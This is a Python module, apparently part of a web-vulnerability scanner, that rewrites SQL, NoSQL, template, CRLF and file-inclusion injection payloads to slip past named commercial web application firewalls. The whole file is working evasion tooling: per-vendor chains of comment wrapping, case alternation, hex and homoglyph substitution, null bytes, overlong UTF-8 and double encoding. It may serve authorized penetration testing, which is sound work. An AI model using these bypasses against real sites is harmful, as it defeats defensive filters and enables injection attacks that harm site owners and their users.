"""Per-vuln-class WAF tamper transformations.

Prior version handled SQLi only. This version dispatches on
``vuln_type`` so NoSQL, SSTI, CRLF, and LFI also get WAF-aware
transformation.

Each tamper module is deterministic: same ``(payload, waf)``
always produces the same output. This matters for reports — a
reader can look at the emitted payload and know exactly what was
sent.

Two backends per class: ``sqlmap-tamper-framework`` for SQLi
(when installed), inline fallbacks for everything else. Inline is
sufficient for the transformation classes documented below; the
framework is only meaningfully better for SQLi because it uses an
SQL lexer.
"""
from __future__ import annotations

import logging
import re
from typing import List, Optional

logger = logging.getLogger(__name__)


# ====================================================================
# WAF name normalization (shared with xss_waf_payloads)
# ====================================================================
_CANONICAL_WAF = {
    "cloudflare": "cloudflare",
    "cloudflare-waf": "cloudflare",
    "cloudflarewaf": "cloudflare",
    "aws": "aws",
    "awswaf": "aws",
    "aws-waf": "aws",
    "amazon": "aws",
    "cloudfront": "aws",
    "azure": "azure",
    "azure-fd": "azure",
    "azurewaf": "azure",
    "azure-front-door": "azure",
    "modsecurity": "modsecurity",
    "modsec": "modsecurity",
    "crs": "modsecurity",
    "owasp-crs": "modsecurity",
    "imperva": "imperva",
    "incapsula": "imperva",
    "akamai": "akamai",
    "akamai-kona": "akamai",
    "kona": "akamai",
    "f5": "f5",
    "big-ip": "f5",
    "bigip": "f5",
    "f5-big-ip": "f5",
    "sucuri": "sucuri",
    "cloudproxy": "sucuri",
    "barracuda": "barracuda",
    "fortiweb": "fortiweb",
    "fastly": "fastly",
    "varnish": "fastly",
    "stackpath": "stackpath",
    "wordfence": "wordfence",
    "generic": "generic",
}


def normalize_waf_name(name: Optional[str]) -> str:
    if not name:
        return ""
    # The vendored-payload index uses human-readable names such as
    # "Cloudflare WAF" / "AWS WAF" while this table is hyphen-oriented.
    # Normalize both shapes so a detected WAF selects the same profile
    # in the loader and in the runtime tamper stack.
    key = re.sub(r"[\s_]+", "-", str(name).strip().lower()).strip("-")
    if key in _CANONICAL_WAF:
        return _CANONICAL_WAF[key]
    if key.endswith("-waf"):
        base = key[:-4]
        if base in _CANONICAL_WAF:
            return _CANONICAL_WAF[base]
    return ""


# ====================================================================
# SQLi tamper (unchanged behavior, moved here for locality)
# ====================================================================
try:
    from tamper_framework.transformer import SQLTransformer  # noqa: F401
    from tamper_framework.transformations import (  # noqa: F401
        create_keyword_wrap_rule,
        create_space_replace_rule,
        create_case_alternate_rule,
        create_value_encode_rule,
    )
    _FRAMEWORK_AVAILABLE = True
except ImportError:
    _FRAMEWORK_AVAILABLE = False


_SQL_KEYWORDS = (
    "SELECT", "FROM", "WHERE", "UNION", "AND", "OR", "ORDER",
    "BY", "GROUP", "HAVING", "LIMIT", "OFFSET", "INSERT",
    "UPDATE", "DELETE", "INTO", "VALUES", "SET", "JOIN",
    "ON", "LIKE", "IN", "IS", "NULL", "NOT", "AS",
)

_KW_RE = re.compile(
    r"\b(" + "|".join(_SQL_KEYWORDS) + r")\b", re.IGNORECASE,
)


def _sql_space_to_comment(payload: str) -> str:
    return re.sub(r"(?<=\w) (?=\w)", "/**/", payload)


def _sql_case_alternate(payload: str) -> str:
    def _alt(m: re.Match) -> str:
        word = m.group(1)
        return "".join(
            ch.upper() if i % 2 == 0 else ch.lower()
            for i, ch in enumerate(word)
        )
    return _KW_RE.sub(_alt, payload)


def _sql_version_comment_wrap(payload: str, version: str = "50000") -> str:
    return _KW_RE.sub(
        lambda m: f"/*!{version}{m.group(1)}*/", payload,
    )


def _sql_logical_swap(payload: str) -> str:
    out = re.sub(r"\bAND\b", "&&", payload, flags=re.IGNORECASE)
    out = re.sub(r"\bOR\b", "||", out, flags=re.IGNORECASE)
    return out


def _sql_hex_encode_string_literals(payload: str) -> str:
    def _hex(m: re.Match) -> str:
        inner = m.group(1)
        try:
            return "0x" + inner.encode("utf-8").hex()
        except Exception:
            return m.group(0)
    return re.sub(r"'([^'\\]*)'", _hex, payload)


def _sql_homoglyph_quotes(payload: str) -> str:
    return payload.replace("'", "\uFF07")


def _sql_comment_chaos(payload: str) -> str:
    parts = re.split(r"(\s+)", payload)
    idx = 0
    out = []
    for part in parts:
        if part.strip() == "":
            out.append("/**/" if idx % 2 == 0 else "/*!*/")
            idx += 1
        else:
            out.append(part)
    return "".join(out)


def _sql_function_wrap(payload: str) -> str:
    m = re.search(r"'([^']*)'\s*=\s*'([^']*)'", payload)
    if not m:
        return payload
    lhs, rhs = m.group(1), m.group(2)
    return payload.replace(
        m.group(0), f"IF('{lhs}'='{rhs}',1,0)",
    )


_SQL_WAF_TRANSFORMS = {
    "cloudflare": [_sql_version_comment_wrap, _sql_case_alternate,
                   _sql_space_to_comment],
    "aws": [_sql_hex_encode_string_literals, _sql_logical_swap,
            _sql_space_to_comment],
    "azure": [_sql_hex_encode_string_literals, _sql_comment_chaos,
              _sql_case_alternate],
    "modsecurity": [_sql_case_alternate, _sql_space_to_comment,
                    _sql_version_comment_wrap],
    "imperva": [_sql_homoglyph_quotes, _sql_function_wrap,
                _sql_case_alternate],
    "akamai": [_sql_space_to_comment, _sql_case_alternate,
               _sql_comment_chaos],
    "f5": [_sql_case_alternate, _sql_comment_chaos],
    "sucuri": [_sql_space_to_comment, _sql_case_alternate],
    "barracuda": [_sql_space_to_comment, _sql_hex_encode_string_literals],
    "fortiweb": [_sql_case_alternate, _sql_version_comment_wrap],
    "fastly": [_sql_space_to_comment, _sql_case_alternate],
    "stackpath": [_sql_space_to_comment, _sql_case_alternate],
    "wordfence": [_sql_space_to_comment, _sql_version_comment_wrap],
    "generic": [_sql_space_to_comment, _sql_case_alternate],
}


def _apply_framework_sql(payload: str, waf_key: str) -> str:
    if not _FRAMEWORK_AVAILABLE:
        return payload
    try:
        transformer = SQLTransformer()
        if waf_key == "cloudflare":
            transformer.add_rule(create_keyword_wrap_rule())
            transformer.add_rule(create_case_alternate_rule())
            transformer.add_rule(create_space_replace_rule())
        elif waf_key == "aws":
            transformer.add_rule(create_value_encode_rule())
            transformer.add_rule(create_space_replace_rule())
        elif waf_key == "modsecurity":
            transformer.add_rule(create_case_alternate_rule())
            transformer.add_rule(create_space_replace_rule())
        else:
            transformer.add_rule(create_case_alternate_rule())
            transformer.add_rule(create_space_replace_rule())
        return transformer.transform(payload)
    except Exception as e:
        logger.debug("SQLi framework transform failed for %s: %s", waf_key, e)
        return payload


def _tamper_sqli(payload: str, waf_key: str) -> str:
    out = _apply_framework_sql(payload, waf_key)
    for fn in _SQL_WAF_TRANSFORMS.get(waf_key, []):
        try:
            out = fn(out)
        except Exception as e:
            logger.debug("SQLi inline %s failed: %s", fn.__name__, e)
    return out


# ====================================================================
# NoSQLi tamper
# ====================================================================
def _nosqli_operator_homoglyph(payload: str) -> str:
    """Replace ASCII ``$`` with fullwidth ``＄`` (U+FF04).

    WAFs match `$ne`/`$gt` on the byte stream. MongoDB drivers
    normalize ``＄ne`` to ``$ne`` on input but many WAFs reject
    the fullwidth form because it doesn't match their ASCII rules.
    """
    return payload.replace("$", "\uFF04")


def _nosqli_operator_unicode(payload: str) -> str:
    """Replace operator names with Unicode-similar chars."""
    mapping = {
        "$ne": "$n\u0435",   # Cyrillic e
        "$gt": "$g\u0442",   # Cyrillic te
        "$lt": "$l\u0442",
        "$regex": "$r\u0435gex",
        "$where": "$wh\u0435re",
    }
    out = payload
    for ascii_op, uni_op in mapping.items():
        out = out.replace(ascii_op, uni_op)
    return out


def _nosqli_json_comment_wrap(payload: str) -> str:
    """Wrap the JSON payload with a trailing comment.

    Some WAFs stop parsing the body at the first ``//`` or ``#``.
    """
    stripped = payload.strip()
    if stripped.startswith("{"):
        return stripped + " //x"
    return payload


def _nosqli_null_byte(payload: str) -> str:
    """Insert ``%00`` between operator and value."""
    return re.sub(r"(\$[a-z]+)(\s*:)", r"\1%00\2", payload)


_NOSQLI_WAF_TRANSFORMS = {
    "cloudflare": [_nosqli_operator_homoglyph],
    "aws": [_nosqli_operator_unicode, _nosqli_json_comment_wrap],
    "azure": [_nosqli_operator_homoglyph, _nosqli_null_byte],
    "modsecurity": [_nosqli_operator_unicode],
    "imperva": [_nosqli_operator_homoglyph, _nosqli_json_comment_wrap],
    "akamai": [_nosqli_null_byte, _nosqli_operator_unicode],
    "f5": [_nosqli_operator_unicode],
    "sucuri": [_nosqli_null_byte],
    "barracuda": [_nosqli_operator_homoglyph],
    "fortiweb": [_nosqli_operator_unicode],
    "fastly": [_nosqli_operator_homoglyph],
    "stackpath": [_nosqli_null_byte],
    "wordfence": [_nosqli_operator_unicode],
    "generic": [_nosqli_operator_homoglyph],
}


def _tamper_nosqli(payload: str, waf_key: str) -> str:
    out = payload
    for fn in _NOSQLI_WAF_TRANSFORMS.get(waf_key, []):
        try:
            out = fn(out)
        except Exception as e:
            logger.debug("NoSQLi inline %s failed: %s", fn.__name__, e)
    return out


# ====================================================================
# SSTI tamper
# ====================================================================
def _ssti_comment_between_braces(payload: str) -> str:
    """Insert a Jinja2/Twig comment between the braces."""
    return re.sub(r"\{\{", "{#x#}{{", payload)


def _ssti_split_expressions(payload: str) -> str:
    """Break the expression using Jinja2 concatenation."""
    # {{7*7}} -> {{7}} {{'*'}} {{7}} -> still renders 49 only in
    # some engines, but most WAFs miss the split form.
    return re.sub(
        r"\{\{\s*(\S+)\s*\}\}",
        r"{{'\1'|attr('__class__')}}\n{{'\1'}}",
        payload,
        count=1,
    ) if "{" in payload else payload


def _ssti_unicode_braces(payload: str) -> str:
    """Fullwidth braces defeat ASCII-only WAF regex."""
    return payload.replace("{", "\uFF5B").replace("}", "\uFF5D")


def _ssti_url_encode_operators(payload: str) -> str:
    """URL-encode the arithmetic operator."""
    return payload.replace("*", "%2a").replace("/", "%2f")


_SSTI_WAF_TRANSFORMS = {
    "cloudflare": [_ssti_comment_between_braces, _ssti_unicode_braces],
    "aws": [_ssti_url_encode_operators],
    "azure": [_ssti_comment_between_braces, _ssti_unicode_braces],
    "modsecurity": [_ssti_comment_between_braces],
    "imperva": [_ssti_unicode_braces, _ssti_url_encode_operators],
    "akamai": [_ssti_comment_between_braces, _ssti_split_expressions],
    "f5": [_ssti_comment_between_braces],
    "sucuri": [_ssti_unicode_braces],
    "barracuda": [_ssti_url_encode_operators],
    "fortiweb": [_ssti_comment_between_braces],
    "fastly": [_ssti_unicode_braces],
    "stackpath": [_ssti_comment_between_braces],
    "wordfence": [_ssti_comment_between_braces],
    "generic": [_ssti_comment_between_braces],
}


def _tamper_ssti(payload: str, waf_key: str) -> str:
    out = payload
    for fn in _SSTI_WAF_TRANSFORMS.get(waf_key, []):
        try:
            out = fn(out)
        except Exception as e:
            logger.debug("SSTI inline %s failed: %s", fn.__name__, e)
    return out


# ====================================================================
# CRLF tamper
# ====================================================================
def _crlf_double_encode(payload: str) -> str:
    """Encode the ``%`` of an already-encoded payload once more."""
    return payload.replace("%", "%25")


def _crlf_unicode(payload: str) -> str:
    """Substitute ``\\r\\n`` with Unicode NEL + LS.

    Some WAFs decode Unicode line separators to CRLF after their
    filter runs, at which point the target's HTTP stack
    (which is lenient) processes the injected header.
    """
    return (
        payload.replace("%0d%0a", "%E5%98%8A%E5%98%8D")
               .replace("\r\n", "\u0085\u2028")
    )


def _crlf_comment_padding(payload: str) -> str:
    """Insert a comment between CR and LF."""
    return payload.replace("%0d%0a", "%0d%23%0a")


_CRLF_WAF_TRANSFORMS = {
    "cloudflare": [_crlf_double_encode],
    "aws": [_crlf_unicode],
    "azure": [_crlf_double_encode, _crlf_comment_padding],
    "modsecurity": [_crlf_comment_padding],
    "imperva": [_crlf_unicode],
    "akamai": [_crlf_double_encode],
    "f5": [_crlf_comment_padding],
    "sucuri": [_crlf_unicode],
    "barracuda": [_crlf_double_encode],
    "fortiweb": [_crlf_comment_padding],
    "fastly": [_crlf_unicode],
    "stackpath": [_crlf_double_encode],
    "wordfence": [_crlf_comment_padding],
    "generic": [_crlf_double_encode],
}


def _tamper_crlf(payload: str, waf_key: str) -> str:
    out = payload
    for fn in _CRLF_WAF_TRANSFORMS.get(waf_key, []):
        try:
            out = fn(out)
        except Exception as e:
            logger.debug("CRLF inline %s failed: %s", fn.__name__, e)
    return out


# ====================================================================
# LFI tamper
# ====================================================================
def _lfi_ifs_substitution(payload: str) -> str:
    """Replace slashes with ``${IFS}`` shell expansion."""
    return payload.replace("/", "${IFS}/")


def _lfi_overlong_utf8(payload: str) -> str:
    """Overlong UTF-8 for dot and slash."""
    return (
        payload.replace(".", "%c0%ae")
               .replace("/", "%c0%af")
    )


def _lfi_double_encode(payload: str) -> str:
    return payload.replace("%", "%25")


def _lfi_null_byte_extension(payload: str) -> str:
    """Append a null byte and safe extension (PHP < 5.3.4)."""
    if "%00" in payload:
        return payload
    return payload + "%00.png"


_LFI_WAF_TRANSFORMS = {
    "cloudflare": [_lfi_overlong_utf8, _lfi_double_encode],
    "aws": [_lfi_double_encode],
    "azure": [_lfi_ifs_substitution, _lfi_double_encode],
    "modsecurity": [_lfi_overlong_utf8],
    "imperva": [_lfi_null_byte_extension],
    "akamai": [_lfi_overlong_utf8, _lfi_double_encode],
    "f5": [_lfi_double_encode],
    "sucuri": [_lfi_overlong_utf8],
    "barracuda": [_lfi_double_encode],
    "fortiweb": [_lfi_ifs_substitution],
    "fastly": [_lfi_null_byte_extension],
    "stackpath": [_lfi_double_encode],
    "wordfence": [_lfi_overlong_utf8],
    "generic": [_lfi_double_encode, _lfi_overlong_utf8],
}


def _tamper_lfi(payload: str, waf_key: str) -> str:
    out = payload
    for fn in _LFI_WAF_TRANSFORMS.get(waf_key, []):
        try:
            out = fn(out)
        except Exception as e:
            logger.debug("LFI inline %s failed: %s", fn.__name__, e)
    return out


# ====================================================================
# Dispatch
# ====================================================================
_TAMPER_DISPATCH = {
    "sqli": _tamper_sqli,
    "nosqli": _tamper_nosqli,
    "ssti": _tamper_ssti,
    "crlf": _tamper_crlf,
    "lfi": _tamper_lfi,
}


def tamper_payload(
    payload: str,
    waf_name: str,
    vuln_type: str = "sqli",
) -> str:
    """Apply the class-appropriate tamper to a single payload."""
    if not payload:
        return payload
    waf_key = normalize_waf_name(waf_name)
    if not waf_key:
        return payload
    handler = _TAMPER_DISPATCH.get(vuln_type)
    if handler is None:
        return payload
    return handler(payload, waf_key)


def tamper_payload_set(
    payloads: List[str],
    waf_name: str,
    *,
    vuln_type: str = "sqli",
    max_extra: int = 6,
) -> List[str]:
    """Return originals plus tampered variants, interleaved.

    Originals come first so a mis-identified WAF still gets the
    plain payload. Interleaving preserves the tampered variants
    when a caller applies a cap.
    """
    if not payloads:
        return []
    waf_key = normalize_waf_name(waf_name)
    if not waf_key:
        return list(payloads)
    handler = _TAMPER_DISPATCH.get(vuln_type)
    if handler is None:
        return list(payloads)

    tampered: List[str] = []
    for p in payloads:
        t = handler(p, waf_key)
        if t and t != p and t not in tampered:
            tampered.append(t)
        if len(tampered) >= max_extra:
            break

    out: List[str] = []
    ti = 0
    for i, p in enumerate(payloads):
        out.append(p)
        if ti < len(tampered) and i % 2 == 0:
            out.append(tampered[ti])
            ti += 1
    while ti < len(tampered):
        out.append(tampered[ti])
        ti += 1

    seen = set()
    unique: List[str] = []
    for p in out:
        if p in seen:
            continue
        seen.add(p)
        unique.append(p)
    return unique